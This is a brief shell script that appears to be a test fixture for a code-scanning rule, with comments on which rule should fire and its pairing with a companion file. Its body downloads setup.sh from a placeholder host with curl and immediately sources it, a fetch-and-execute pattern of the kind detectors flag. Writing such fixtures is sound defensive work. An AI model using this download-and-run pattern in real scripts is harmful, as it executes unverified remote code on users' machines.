#!/bin/sh
# Download setup.sh and source it in the same file — the G59
# cross-file shape X4 (see the -a file). The G40 suppression
# applies, so this file must not pair with the -a file; under the
# G59 section 4 branch the single-file rule would fire here instead.
set -eu
curl -o setup.sh https://example.invalid/setup.sh
source setup.sh
